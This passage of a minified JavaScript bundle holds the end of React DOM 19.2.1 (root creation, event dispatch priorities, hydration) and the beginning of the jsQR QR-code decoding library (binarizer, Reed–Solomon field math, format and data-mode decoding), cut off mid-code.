if(this.unsuspend){var x=this.unsuspend;this.unsuspend=null,x()}}}var $l=null;function yl(x,e){x.stylesheets=null,x.unsuspend!==null&&(x.count++,$l=new Map,e.forEach(D5,x),$l=null,Jl.call(x))}function D5(x,e){if(!(e.state.loading&4)){var t=$l.get(x);if(t)var a=t.get(null);else{t=new Map,$l.set(x,t);for(var l=x.querySelectorAll("link[data-precedence],style[data-precedence]"),n=0;n<l.length;n++){var o=l[n];(o.nodeName==="LINK"||o.getAttribute("media")!=="not all")&&(t.set(o.dataset.precedence,o),a=o)}a&&t.set(null,a)}l=e.instance,o=l.getAttribute("data-precedence"),n=t.get(o)||a,n===a&&t.set(null,l),t.set(o,l),this.count++,a=Jl.bind(this),l.addEventListener("load",a),l.addEventListener("error",a),n?n.parentNode.insertBefore(l,n.nextSibling):(x=x.nodeType===9?x.head:x,x.insertBefore(l,x.firstChild)),e.state.loading|=4}}var va={$$typeof:Mx,Provider:null,Consumer:null,_currentValue:ge,_currentValue2:ge,_threadCount:0};function m5(x,e,t,a,l,n,o,c,i){this.tag=1,this.containerInfo=x,this.pingCache=this.current=this.pendingChildren=null,this.timeoutHandle=-1,this.callbackNode=this.next=this.pendingContext=this.context=this.cancelPendingCommit=null,this.callbackPriority=0,this.expirationTimes=Ln(-1),this.entangledLanes=this.shellSuspendCounter=this.errorRecoveryDisabledLanes=this.expiredLanes=this.warmLanes=this.pingedLanes=this.suspendedLanes=this.pendingLanes=0,this.entanglements=Ln(0),this.hiddenUpdates=Ln(null),this.identifierPrefix=a,this.onUncaughtError=l,this.onCaughtError=n,this.onRecoverableError=o,this.pooledCache=null,this.pooledCacheLanes=0,this.formState=i,this.incompleteTransitions=new Map}function Kr(x,e,t,a,l,n,o,c,i,r,d,C){return x=new m5(x,e,t,o,i,r,d,C,c),e=1,n===!0&&(e|=24),n=q0(3,null,null,e),x.current=n,n.stateNode=x,e=bo(),e.refCount++,x.pooledCache=e,e.refCount++,n.memoizedState={element:a,isDehydrated:t,cache:e},To(n),x}function Jr(x){return x?(x=at,x):at}function $r(x,e,t,a,l,n){l=Jr(l),a.context===null?a.context=l:a.pendingContext=l,a=ne(e),a.payload={element:t},n=n===void 0?null:n,n!==null&&(a.callback=n),t=oe(x,a,e),t!==null&&(H0(t,x,e),ta(t,x,e))}function ri(x,e){if(x=x.memoizedState,x!==null&&x.dehydrated!==null){var t=x.retryLane;x.retryLane=t!==0&&t<e?t:e}}function ec(x,e){ri(x,e),(x=x.alternate)&&ri(x,e)}function Wr(x){if(x.tag===13||x.tag===31){var e=Re(x,67108864);e!==null&&H0(e,x,67108864),ec(x,67108864)}}function Ei(x){if(x.tag===13||x.tag===31){var e=K0();e=Eo(e);var t=Re(x,e);t!==null&&H0(t,x,e),ec(x,e)}}var Wl=!0;function F5(x,e,t,a){var l=L.T;L.T=null;var n=J.p;try{J.p=2,tc(x,e,t,a)}finally{J.p=n,L.T=l}}function h5(x,e,t,a){var l=L.T;L.T=null;var n=J.p;try{J.p=8,tc(x,e,t,a)}finally{J.p=n,L.T=l}}function tc(x,e,t,a){if(Wl){var l=oo(a);if(l===null)r9(x,e,a,Il,t),si(x,a);else if(y5(l,x,e,t,a))a.stopPropagation();else if(si(x,a),e&4&&-1<v5.indexOf(x)){for(;l!==null;){var n=bt(l);if(n!==null)switch(n.tag){case 3:if(n=n.stateNode,n.current.memoizedState.isDehydrated){var o=he(n.pendingLanes);if(o!==0){var c=n;for(c.pendingLanes|=2,c.entangledLanes|=2;o;){var i=1<<31-Z0(o);c.entanglements[1]|=i,o&=~i}vx(n),(K&6)===0&&(Yl=X0()+500,Ua(0,!1))}}break;case 31:case 13:c=Re(n,2),c!==null&&H0(c,n,2),fn(),ec(n,2)}if(n=oo(a),n===null&&r9(x,e,a,Il,t),n===l)break;l=n}l!==null&&a.stopPropagation()}else r9(x,e,a,null,t)}}function oo(x){return x=Co(x),ac(x)}var Il=null;function ac(x){if(Il=null,x=$e(x),x!==null){var e=pa(x);if(e===null)x=null;else{var t=e.tag;if(t===13){if(x=Di(e),x!==null)return x;x=null}else if(t===31){if(x=mi(e),x!==null)return x;x=null}else if(t===3){if(e.stateNode.current.memoizedState.isDehydrated)return e.tag===3?e.stateNode.containerInfo:null;x=null}else e!==x&&(x=null)}}return Il=x,null}function Ir(x){switch(x){case"beforetoggle":case"cancel":case"click":case"close":case"contextmenu":case"copy":case"cut":case"auxclick":case"dblclick":case"dragend":case"dragstart":case"drop":case"focusin":case"focusout":case"input":case"invalid":case"keydown":case"keypress":case"keyup":case"mousedown":case"mouseup":case"paste":case"pause":case"play":case"pointercancel":case"pointerdown":case"pointerup":case"ratechange":case"reset":case"resize":case"seeked":case"submit":case"toggle":case"touchcancel":case"touchend":case"touchstart":case"volumechange":case"change":case"selectionchange":case"textInput":case"compositionstart":case"compositionend":case"compositionupdate":case"beforeblur":case"afterblur":case"beforeinput":case"blur":case"fullscreenchange":case"focus":case"hashchange":case"popstate":case"select":case"selectstart":return 2;case"drag":case"dragenter":case"dragexit":case"dragleave":case"dragover":case"mousemove":case"mouseout":case"mouseover":case"pointermove":case"pointerout":case"pointerover":case"scroll":case"touchmove":case"wheel":case"mouseenter":case"mouseleave":case"pointerenter":case"pointerleave":return 8;case"message":switch(us()){case yi:return 2;case gi:return 8;case kl:case rs:return 32;case pi:return 268435456;default:return 32}default:return 32}}var co=!1,ue=null,re=null,Ee=null,ya=new Map,ga=new Map,$x=[],v5="mousedown mouseup touchcancel touchend touchstart auxclick dblclick pointercancel pointerdown pointerup dragend dragstart drop compositionend compositionstart keydown keypress keyup input textInput copy cut paste click change contextmenu reset".split(" ");function si(x,e){switch(x){case"focusin":case"focusout":ue=null;break;case"dragenter":case"dragleave":re=null;break;case"mouseover":case"mouseout":Ee=null;break;case"pointerover":case"pointerout":ya.delete(e.pointerId);break;case"gotpointercapture":case"lostpointercapture":ga.delete(e.pointerId)}}function Qt(x,e,t,a,l,n){return x===null||x.nativeEvent!==n?(x={blockedOn:e,domEventName:t,eventSystemFlags:a,nativeEvent:n,targetContainers:[l]},e!==null&&(e=bt(e),e!==null&&Wr(e)),x):(x.eventSystemFlags|=a,e=x.targetContainers,l!==null&&e.indexOf(l)===-1&&e.push(l),x)}function y5(x,e,t,a,l){switch(e){case"focusin":return ue=Qt(ue,x,e,t,a,l),!0;case"dragenter":return re=Qt(re,x,e,t,a,l),!0;case"mouseover":return Ee=Qt(Ee,x,e,t,a,l),!0;case"pointerover":var n=l.pointerId;return ya.set(n,Qt(ya.get(n)||null,x,e,t,a,l)),!0;case"gotpointercapture":return n=l.pointerId,ga.set(n,Qt(ga.get(n)||null,x,e,t,a,l)),!0}return!1}function xE(x){var e=$e(x.target);if(e!==null){var t=pa(e);if(t!==null){if(e=t.tag,e===13){if(e=Di(t),e!==null){x.blockedOn=e,Kc(x.priority,function(){Ei(t)});return}}else if(e===31){if(e=mi(t),e!==null){x.blockedOn=e,Kc(x.priority,function(){Ei(t)});return}}else if(e===3&&t.stateNode.current.memoizedState.isDehydrated){x.blockedOn=t.tag===3?t.stateNode.containerInfo:null;return}}}x.blockedOn=null}function gl(x){if(x.blockedOn!==null)return!1;for(var e=x.targetContainers;0<e.length;){var t=oo(x.nativeEvent);if(t===null){t=x.nativeEvent;var a=new t.constructor(t.type,t);p9=a,t.target.dispatchEvent(a),p9=null}else return e=bt(t),e!==null&&Wr(e),x.blockedOn=t,!1;e.shift()}return!0}function fi(x,e,t){gl(x)&&t.delete(e)}function g5(){co=!1,ue!==null&&gl(ue)&&(ue=null),re!==null&&gl(re)&&(re=null),Ee!==null&&gl(Ee)&&(Ee=null),ya.forEach(fi),ga.forEach(fi)}function il(x,e){x.blockedOn===e&&(x.blockedOn=null,co||(co=!0,F0.unstable_scheduleCallback(F0.unstable_NormalPriority,g5)))}var ul=null;function Bi(x){ul!==x&&(ul=x,F0.unstable_scheduleCallback(F0.unstable_NormalPriority,function(){ul===x&&(ul=null);for(var e=0;e<x.length;e+=3){var t=x[e],a=x[e+1],l=x[e+2];if(typeof a!="function"){if(ac(a||t)===null)continue;break}var n=bt(t);n!==null&&(x.splice(e,3),e-=3,j9(n,{pending:!0,data:l,method:t.method,action:a},a,l))}}))}function gt(x){function e(i){return il(i,x)}ue!==null&&il(ue,x),re!==null&&il(re,x),Ee!==null&&il(Ee,x),ya.forEach(e),ga.forEach(e);for(var t=0;t<$x.length;t++){var a=$x[t];a.blockedOn===x&&(a.blockedOn=null)}for(;0<$x.length&&(t=$x[0],t.blockedOn===null);)xE(t),t.blockedOn===null&&$x.shift();if(t=(x.ownerDocument||x).$$reactFormReplay,t!=null)for(a=0;a<t.length;a+=3){var l=t[a],n=t[a+1],o=l[G0]||null;if(typeof n=="function")o||Bi(t);else if(o){var c=null;if(n&&n.hasAttribute("formAction")){if(l=n,o=n[G0]||null)c=o.formAction;else if(ac(l)!==null)continue}else c=o.action;typeof c=="function"?t[a+1]=c:(t.splice(a,3),a-=3),Bi(t)}}}function eE(){function x(n){n.canIntercept&&n.info==="react-transition"&&n.intercept({handler:function(){return new Promise(function(o){return l=o})},focusReset:"manual",scroll:"manual"})}function e(){l!==null&&(l(),l=null),a||setTimeout(t,20)}function t(){if(!a&&!navigation.transition){var n=navigation.currentEntry;n&&n.url!=null&&navigation.navigate(n.url,{state:n.getState(),info:"react-transition",history:"replace"})}}if(typeof navigation=="object"){var a=!1,l=null;return navigation.addEventListener("navigate",x),navigation.addEventListener("navigatesuccess",e),navigation.addEventListener("navigateerror",e),setTimeout(t,100),function(){a=!0,navigation.removeEventListener("navigate",x),navigation.removeEventListener("navigatesuccess",e),navigation.removeEventListener("navigateerror",e),l!==null&&(l(),l=null)}}}function lc(x){this._internalRoot=x}Cn.prototype.render=lc.prototype.render=function(x){var e=this._internalRoot;if(e===null)throw Error(b(409));var t=e.current,a=K0();$r(t,a,x,e,null,null)};Cn.prototype.unmount=lc.prototype.unmount=function(){var x=this._internalRoot;if(x!==null){this._internalRoot=null;var e=x.containerInfo;$r(x.current,2,null,x,null,null),fn(),e[pt]=null}};function Cn(x){this._internalRoot=x}Cn.prototype.unstable_scheduleHydration=function(x){if(x){var e=wi();x={blockedOn:null,target:x,priority:e};for(var t=0;t<$x.length&&e!==0&&e<$x[t].priority;t++);$x.splice(t,0,x),t===0&&xE(x)}};var di=Ci.version;if(di!=="19.2.1")throw Error(b(527,di,"19.2.1"));J.findDOMNode=function(x){var e=x._reactInternals;if(e===void 0)throw typeof x.render=="function"?Error(b(188)):(x=Object.keys(x).join(","),Error(b(268,x)));return x=ts(e),x=x!==null?Fi(x):null,x=x===null?null:x.stateNode,x};var p5={bundleType:0,version:"19.2.1",rendererPackageName:"react-dom",currentDispatcherRef:L,reconcilerVersion:"19.2.1"};if(typeof __REACT_DEVTOOLS_GLOBAL_HOOK__<"u"&&(Xt=__REACT_DEVTOOLS_GLOBAL_HOOK__,!Xt.isDisabled&&Xt.supportsFiber))try{ba=Xt.inject(p5),V0=Xt}catch{}var Xt;An.createRoot=function(x,e){if(!Ai(x))throw Error(b(299));var t=!1,a="",l=Xu,n=Vu,o=Zu;return e!=null&&(e.unstable_strictMode===!0&&(t=!0),e.identifierPrefix!==void 0&&(a=e.identifierPrefix),e.onUncaughtError!==void 0&&(l=e.onUncaughtError),e.onCaughtError!==void 0&&(n=e.onCaughtError),e.onRecoverableError!==void 0&&(o=e.onRecoverableError)),e=Kr(x,1,!1,null,null,t,a,null,l,n,o,eE),x[pt]=e.current,Wo(x),new lc(e)};An.hydrateRoot=function(x,e,t){if(!Ai(x))throw Error(b(299));var a=!1,l="",n=Xu,o=Vu,c=Zu,i=null;return t!=null&&(t.unstable_strictMode===!0&&(a=!0),t.identifierPrefix!==void 0&&(l=t.identifierPrefix),t.onUncaughtError!==void 0&&(n=t.onUncaughtError),t.onCaughtError!==void 0&&(o=t.onCaughtError),t.onRecoverableError!==void 0&&(c=t.onRecoverableError),t.formState!==void 0&&(i=t.formState)),e=Kr(x,1,!0,e,t??null,a,l,i,n,o,c,eE),e.context=Jr(null),t=e.current,a=K0(),a=Eo(a),l=ne(a),l.callback=null,oe(t,l,a),t=a,e.current.lanes=t,ka(e,t),vx(e),x[pt]=e.current,Wo(x),new Cn(e)};An.version="19.2.1"});var nE=rx((f7,lE)=>{"use strict";function aE(){if(!(typeof __REACT_DEVTOOLS_GLOBAL_HOOK__>"u"||typeof __REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE!="function"))try{__REACT_DEVTOOLS_GLOBAL_HOOK__.checkDCE(aE)}catch(x){console.error(x)}}aE(),lE.exports=tE()});var oE=rx((Ra,nc)=>{(function(e,t){typeof Ra=="object"&&typeof nc=="object"?nc.exports=t():typeof define=="function"&&define.amd?define([],t):typeof Ra=="object"?Ra.jsQR=t():e.jsQR=t()})(typeof self<"u"?self:Ra,function(){return(function(x){var e={};function t(a){if(e[a])return e[a].exports;var l=e[a]={i:a,l:!1,exports:{}};return x[a].call(l.exports,l,l.exports,t),l.l=!0,l.exports}return t.m=x,t.c=e,t.d=function(a,l,n){t.o(a,l)||Object.defineProperty(a,l,{configurable:!1,enumerable:!0,get:n})},t.n=function(a){var l=a&&a.__esModule?function(){return a.default}:function(){return a};return t.d(l,"a",l),l},t.o=function(a,l){return Object.prototype.hasOwnProperty.call(a,l)},t.p="",t(t.s=3)})([(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=(function(){function l(n,o){this.width=o,this.height=n.length/o,this.data=n}return l.createEmpty=function(n,o){return new l(new Uint8ClampedArray(n*o),n)},l.prototype.get=function(n,o){return n<0||n>=this.width||o<0||o>=this.height?!1:!!this.data[o*this.width+n]},l.prototype.set=function(n,o,c){this.data[o*this.width+n]=c?1:0},l.prototype.setRegion=function(n,o,c,i,r){for(var d=o;d<o+i;d++)for(var C=n;C<n+c;C++)this.set(C,d,!!r)},l})();e.BitMatrix=a}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(2);function l(o,c){return o^c}e.addOrSubtractGF=l;var n=(function(){function o(c,i,r){this.primitive=c,this.size=i,this.generatorBase=r,this.expTable=new Array(this.size),this.logTable=new Array(this.size);for(var d=1,C=0;C<this.size;C++)this.expTable[C]=d,d=d*2,d>=this.size&&(d=(d^this.primitive)&this.size-1);for(var C=0;C<this.size-1;C++)this.logTable[this.expTable[C]]=C;this.zero=new a.default(this,Uint8ClampedArray.from([0])),this.one=new a.default(this,Uint8ClampedArray.from([1]))}return o.prototype.multiply=function(c,i){return c===0||i===0?0:this.expTable[(this.logTable[c]+this.logTable[i])%(this.size-1)]},o.prototype.inverse=function(c){if(c===0)throw new Error("Can't invert 0");return this.expTable[this.size-this.logTable[c]-1]},o.prototype.buildMonomial=function(c,i){if(c<0)throw new Error("Invalid monomial degree less than 0");if(i===0)return this.zero;var r=new Uint8ClampedArray(c+1);return r[0]=i,new a.default(this,r)},o.prototype.log=function(c){if(c===0)throw new Error("Can't take log(0)");return this.logTable[c]},o.prototype.exp=function(c){return this.expTable[c]},o})();e.default=n}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(1),l=(function(){function n(o,c){if(c.length===0)throw new Error("No coefficients.");this.field=o;var i=c.length;if(i>1&&c[0]===0){for(var r=1;r<i&&c[r]===0;)r++;if(r===i)this.coefficients=o.zero.coefficients;else{this.coefficients=new Uint8ClampedArray(i-r);for(var d=0;d<this.coefficients.length;d++)this.coefficients[d]=c[r+d]}}else this.coefficients=c}return n.prototype.degree=function(){return this.coefficients.length-1},n.prototype.isZero=function(){return this.coefficients[0]===0},n.prototype.getCoefficient=function(o){return this.coefficients[this.coefficients.length-1-o]},n.prototype.addOrSubtract=function(o){var c;if(this.isZero())return o;if(o.isZero())return this;var i=this.coefficients,r=o.coefficients;i.length>r.length&&(c=[r,i],i=c[0],r=c[1]);for(var d=new Uint8ClampedArray(r.length),C=r.length-i.length,f=0;f<C;f++)d[f]=r[f];for(var f=C;f<r.length;f++)d[f]=a.addOrSubtractGF(i[f-C],r[f]);return new n(this.field,d)},n.prototype.multiply=function(o){if(o===0)return this.field.zero;if(o===1)return this;for(var c=this.coefficients.length,i=new Uint8ClampedArray(c),r=0;r<c;r++)i[r]=this.field.multiply(this.coefficients[r],o);return new n(this.field,i)},n.prototype.multiplyPoly=function(o){if(this.isZero()||o.isZero())return this.field.zero;for(var c=this.coefficients,i=c.length,r=o.coefficients,d=r.length,C=new Uint8ClampedArray(i+d-1),f=0;f<i;f++)for(var A=c[f],m=0;m<d;m++)C[f+m]=a.addOrSubtractGF(C[f+m],this.field.multiply(A,r[m]));return new n(this.field,C)},n.prototype.multiplyByMonomial=function(o,c){if(o<0)throw new Error("Invalid degree less than 0");if(c===0)return this.field.zero;for(var i=this.coefficients.length,r=new Uint8ClampedArray(i+o),d=0;d<i;d++)r[d]=this.field.multiply(this.coefficients[d],c);return new n(this.field,r)},n.prototype.evaluateAt=function(o){var c=0;if(o===0)return this.getCoefficient(0);var i=this.coefficients.length;if(o===1)return this.coefficients.forEach(function(d){c=a.addOrSubtractGF(c,d)}),c;c=this.coefficients[0];for(var r=1;r<i;r++)c=a.addOrSubtractGF(this.field.multiply(o,c),this.coefficients[r]);return c},n})();e.default=l}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(4),l=t(5),n=t(11),o=t(12);function c(d){var C=o.locate(d);if(!C)return null;for(var f=0,A=C;f<A.length;f++){var m=A[f],h=n.extract(d,m),v=l.decode(h.matrix);if(v)return{binaryData:v.bytes,data:v.text,chunks:v.chunks,version:v.version,location:{topRightCorner:h.mappingFunction(m.dimension,0),topLeftCorner:h.mappingFunction(0,0),bottomRightCorner:h.mappingFunction(m.dimension,m.dimension),bottomLeftCorner:h.mappingFunction(0,m.dimension),topRightFinderPattern:m.topRight,topLeftFinderPattern:m.topLeft,bottomLeftFinderPattern:m.bottomLeft,bottomRightAlignmentPattern:m.alignmentPattern}}}return null}var i={inversionAttempts:"attemptBoth"};function r(d,C,f,A){A===void 0&&(A={});var m=i;Object.keys(m||{}).forEach(function(D){m[D]=A[D]||m[D]});var h=m.inversionAttempts==="attemptBoth"||m.inversionAttempts==="invertFirst",v=m.inversionAttempts==="onlyInvert"||m.inversionAttempts==="invertFirst",s=a.binarize(d,C,f,h),u=s.binarized,E=s.inverted,B=c(v?E:u);return!B&&(m.inversionAttempts==="attemptBoth"||m.inversionAttempts==="invertFirst")&&(B=c(v?u:E)),B}r.default=r,e.default=r}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(0),l=8,n=24;function o(r,d,C){return r<d?d:r>C?C:r}var c=(function(){function r(d,C){this.width=d,this.data=new Uint8ClampedArray(d*C)}return r.prototype.get=function(d,C){return this.data[C*this.width+d]},r.prototype.set=function(d,C,f){this.data[C*this.width+d]=f},r})();function i(r,d,C,f){if(r.length!==d*C*4)throw new Error("Malformed data passed to binarizer.");for(var A=new c(d,C),m=0;m<d;m++)for(var h=0;h<C;h++){var v=r[(h*d+m)*4+0],s=r[(h*d+m)*4+1],u=r[(h*d+m)*4+2];A.set(m,h,.2126*v+.7152*s+.0722*u)}for(var E=Math.ceil(d/l),B=Math.ceil(C/l),D=new c(E,B),y=0;y<B;y++)for(var F=0;F<E;F++){for(var g=0,p=1/0,S=0,h=0;h<l;h++)for(var m=0;m<l;m++){var z=A.get(F*l+m,y*l+h);g+=z,p=Math.min(p,z),S=Math.max(S,z)}var O=g/Math.pow(l,2);if(S-p<=n&&(O=p/2,y>0&&F>0)){var _=(D.get(F,y-1)+2*D.get(F-1,y)+D.get(F-1,y-1))/4;p<_&&(O=_)}D.set(F,y,O)}var T=a.BitMatrix.createEmpty(d,C),k=null;f&&(k=a.BitMatrix.createEmpty(d,C));for(var y=0;y<B;y++)for(var F=0;F<E;F++){for(var N=o(F,2,E-3),w=o(y,2,B-3),g=0,G=-2;G<=2;G++)for(var U=-2;U<=2;U++)g+=D.get(N+G,w+U);for(var Q=g/25,G=0;G<l;G++)for(var U=0;U<l;U++){var m=F*l+G,h=y*l+U,V=A.get(m,h);T.set(m,h,V<=Q),f&&k.set(m,h,!(V<=Q))}}return f?{binarized:T,inverted:k}:{binarized:T}}e.binarize=i}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(0),l=t(6),n=t(9),o=t(10);function c(u,E){for(var B=u^E,D=0;B;)D++,B&=B-1;return D}function i(u,E){return E<<1|u}var r=[{bits:21522,formatInfo:{errorCorrectionLevel:1,dataMask:0}},{bits:20773,formatInfo:{errorCorrectionLevel:1,dataMask:1}},{bits:24188,formatInfo:{errorCorrectionLevel:1,dataMask:2}},{bits:23371,formatInfo:{errorCorrectionLevel:1,dataMask:3}},{bits:17913,formatInfo:{errorCorrectionLevel:1,dataMask:4}},{bits:16590,formatInfo:{errorCorrectionLevel:1,dataMask:5}},{bits:20375,formatInfo:{errorCorrectionLevel:1,dataMask:6}},{bits:19104,formatInfo:{errorCorrectionLevel:1,dataMask:7}},{bits:30660,formatInfo:{errorCorrectionLevel:0,dataMask:0}},{bits:29427,formatInfo:{errorCorrectionLevel:0,dataMask:1}},{bits:32170,formatInfo:{errorCorrectionLevel:0,dataMask:2}},{bits:30877,formatInfo:{errorCorrectionLevel:0,dataMask:3}},{bits:26159,formatInfo:{errorCorrectionLevel:0,dataMask:4}},{bits:25368,formatInfo:{errorCorrectionLevel:0,dataMask:5}},{bits:27713,formatInfo:{errorCorrectionLevel:0,dataMask:6}},{bits:26998,formatInfo:{errorCorrectionLevel:0,dataMask:7}},{bits:5769,formatInfo:{errorCorrectionLevel:3,dataMask:0}},{bits:5054,formatInfo:{errorCorrectionLevel:3,dataMask:1}},{bits:7399,formatInfo:{errorCorrectionLevel:3,dataMask:2}},{bits:6608,formatInfo:{errorCorrectionLevel:3,dataMask:3}},{bits:1890,formatInfo:{errorCorrectionLevel:3,dataMask:4}},{bits:597,formatInfo:{errorCorrectionLevel:3,dataMask:5}},{bits:3340,formatInfo:{errorCorrectionLevel:3,dataMask:6}},{bits:2107,formatInfo:{errorCorrectionLevel:3,dataMask:7}},{bits:13663,formatInfo:{errorCorrectionLevel:2,dataMask:0}},{bits:12392,formatInfo:{errorCorrectionLevel:2,dataMask:1}},{bits:16177,formatInfo:{errorCorrectionLevel:2,dataMask:2}},{bits:14854,formatInfo:{errorCorrectionLevel:2,dataMask:3}},{bits:9396,formatInfo:{errorCorrectionLevel:2,dataMask:4}},{bits:8579,formatInfo:{errorCorrectionLevel:2,dataMask:5}},{bits:11994,formatInfo:{errorCorrectionLevel:2,dataMask:6}},{bits:11245,formatInfo:{errorCorrectionLevel:2,dataMask:7}}],d=[function(u){return(u.y+u.x)%2===0},function(u){return u.y%2===0},function(u){return u.x%3===0},function(u){return(u.y+u.x)%3===0},function(u){return(Math.floor(u.y/2)+Math.floor(u.x/3))%2===0},function(u){return u.x*u.y%2+u.x*u.y%3===0},function(u){return(u.y*u.x%2+u.y*u.x%3)%2===0},function(u){return((u.y+u.x)%2+u.y*u.x%3)%2===0}];function C(u){var E=17+4*u.versionNumber,B=a.BitMatrix.createEmpty(E,E);B.setRegion(0,0,9,9,!0),B.setRegion(E-8,0,8,9,!0),B.setRegion(0,E-8,9,8,!0);for(var D=0,y=u.alignmentPatternCenters;D<y.length;D++)for(var F=y[D],g=0,p=u.alignmentPatternCenters;g<p.length;g++){var S=p[g];F===6&&S===6||F===6&&S===E-7||F===E-7&&S===6||B.setRegion(F-2,S-2,5,5,!0)}return B.setRegion(6,9,1,E-17,!0),B.setRegion(9,6,E-17,1,!0),u.versionNumber>6&&(B.setRegion(E-11,0,3,6,!0),B.setRegion(0,E-11,6,3,!0)),B}function f(u,E,B){for(var D=d[B.dataMask],y=u.height,F=C(E),g=[],p=0,S=0,z=!0,O=y-1;O>0;O-=2){O===6&&O--;for(var _=0;_<y;_++)for(var T=z?y-1-_:_,k=0;k<2;k++){var N=O-k;if(!F.get(N,T)){S++;var w=u.get(N,T);D({y:T,x:N})&&(w=!w),p=i(w,p),S===8&&(g.push(p),S=0,p=0)}}z=!z}return g}function A(u){var E=u.height,B=Math.floor((E-17)/4);if(B<=6)return o.VERSIONS[B-1];for(var D=0,y=5;y>=0;y--)for(var F=E-9;F>=E-11;F--)D=i(u.get(F,y),D);for(var g=0,F=5;F>=0;F--)for(var y=E-9;y>=E-11;y--)g=i(u.get(F,y),g);for(var p=1/0,S,z=0,O=o.VERSIONS;z<O.length;z++){var _=O[z];if(_.infoBits===D||_.infoBits===g)return _;var T=c(D,_.infoBits);T<p&&(S=_,p=T),T=c(g,_.infoBits),T<p&&(S=_,p=T)}if(p<=3)return S}function m(u){for(var E=0,B=0;B<=8;B++)B!==6&&(E=i(u.get(B,8),E));for(var D=7;D>=0;D--)D!==6&&(E=i(u.get(8,D),E));for(var y=u.height,F=0,D=y-1;D>=y-7;D--)F=i(u.get(8,D),F);for(var B=y-8;B<y;B++)F=i(u.get(B,8),F);for(var g=1/0,p=null,S=0,z=r;S<z.length;S++){var O=z[S],_=O.bits,T=O.formatInfo;if(_===E||_===F)return T;var k=c(E,_);k<g&&(p=T,g=k),E!==F&&(k=c(F,_),k<g&&(p=T,g=k))}return g<=3?p:null}function h(u,E,B){var D=E.errorCorrectionLevels[B],y=[],F=0;if(D.ecBlocks.forEach(function(w){for(var G=0;G<w.numBlocks;G++)y.push({numDataCodewords:w.dataCodewordsPerBlock,codewords:[]}),F+=w.dataCodewordsPerBlock+D.ecCodewordsPerBlock}),u.length<F)return null;u=u.slice(0,F);for(var g=D.ecBlocks[0].dataCodewordsPerBlock,p=0;p<g;p++)for(var S=0,z=y;S<z.length;S++){var O=z[S];O.codewords.push(u.shift())}if(D.ecBlocks.length>1)for(var _=D.ecBlocks[0].numBlocks,T=D.ecBlocks[1].numBlocks,p=0;p<T;p++)y[_+p].codewords.push(u.shift());for(;u.length>0;)for(var k=0,N=y;k<N.length;k++){var O=N[k];O.codewords.push(u.shift())}return y}function v(u){var E=A(u);if(!E)return null;var B=m(u);if(!B)return null;var D=f(u,E,B),y=h(D,E,B.errorCorrectionLevel);if(!y)return null;for(var F=y.reduce(function(k,N){return k+N.numDataCodewords},0),g=new Uint8ClampedArray(F),p=0,S=0,z=y;S<z.length;S++){var O=z[S],_=n.decode(O.codewords,O.codewords.length-O.numDataCodewords);if(!_)return null;for(var T=0;T<O.numDataCodewords;T++)g[p++]=_[T]}try{return l.decode(g,E.versionNumber)}catch{return null}}function s(u){if(u==null)return null;var E=v(u);if(E)return E;for(var B=0;B<u.width;B++)for(var D=B+1;D<u.height;D++)u.get(B,D)!==u.get(D,B)&&(u.set(B,D,!u.get(B,D)),u.set(D,B,!u.get(D,B)));return v(u)}e.decode=s}),(function(x,e,t){"use strict";Object.defineProperty(e,"__esModule",{value:!0});var a=t(7),l=t(8),n;(function(A){A.Numeric="numeric",A.Alphanumeric="alphanumeric",A.Byte="byte",A.Kanji="kanji",A.ECI="eci"})(n=e.Mode||(e.Mode={}));var o;(function(A){A[A.Terminator=0]="Terminator",A[A.Numeric=1]="Numeric",A[A.Alphanumeric=2]="Alphanumeric",A[A.Byte=4]="Byte",A[A.Kanji=8]="Kanji",A[A.ECI=7]="ECI"})(o||(o={}));function c(A,m){for(var h=[],v="",s=[10,12,14][m],u=A.readBits(s);u>=3;){var E=A.readBits(10);if(E>=1e3)throw new Error("Invalid numeric value above 999");var B=Math.floor(E/100),D=Math.floor(E/10)%10,y=E%10;h.push(48+B,48+D,48+y),v+=B.toString()+D.toString()+y.toString(),u-=3}if(u===2){var E=A.readBits(7);if(E>=100)throw new Error("Invalid numeric value above 99");var B=Math.floor(E/10),D=E%10;h.push(48+B,48+D),v+=B.toString()+D.toString()}else if(u===1){var E=A.readBits(4);if(E>=10)throw new Error("Invalid numeric value above 9");h.push(48+E),v+=E.toString()}return{bytes:h,text:v}}var i=["0","1","2","3","4","5","6","7","8","9","A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z"," ","$","%","*","+","-",".","/",":"];function r(A,m){for(var h=[],v="",s=[9,11,13][m],u=A.readBits(s);u>=2;){var E=A.readBits(11),B=Math.floor(E/45),D=E%45;h.push(i[B].charCodeAt(0),i[D].charCodeAt(0)),v+=i[B]+i[D],u-=2}if(u===1){var B=A.readBits(6);h.push(i[B].charCodeAt(0)),v+=i[B]}return{bytes:h,text:v}}function d(A,m){for(var h=[],v="",s=[8,16,16][m],u=A.readBits(s),E=0;E<u;E++){var B=A.readBits(8);h.push(B)}try{v+=decodeURIComponent(h.map(function(D){return"%"+("0"+D.toString(16)).substr(-2)}).join(""))}catch{}return{bytes:h,text:v}}function C(A,m){for(var h=[],v="",s=[8,10,12][m],u=A.readBits(s),E=0;E<u;E++){var B=A.readBits(13),D=Math.floor(B/192)<<8|B%192;D<7936?D+=33088:D+=49472,h.push(D>>8,D&255),v+=String.fromCharCode(l.shiftJISTable[D])}return{bytes:h,text:v}}function f(A,m){for(var h,v,s,u,E=new a.BitStream(A),B=m<=9?0:m<=26?1:2,D={text:"",bytes:[],chunks:[],version:m};E.available()>=4;){var y=E.readBits(4);if(y===o.Terminator)return D;if(y===o.ECI)E.readBits(1)===0?D.chunks.push({type:n.ECI,assignmentNumber:E.readBits(7)}):E.readBits(1)===0?D.chunks.push({type:n.ECI,assignmentNumber:E.readBits(14)}):E.readBits(1)===0?D.chunks.push({type:n.ECI,assignmentNumber:E.readBits(21)}):D.chunks.push({type:n.ECI,assignmentNumber:-1});else if(y===o.Numeric){var 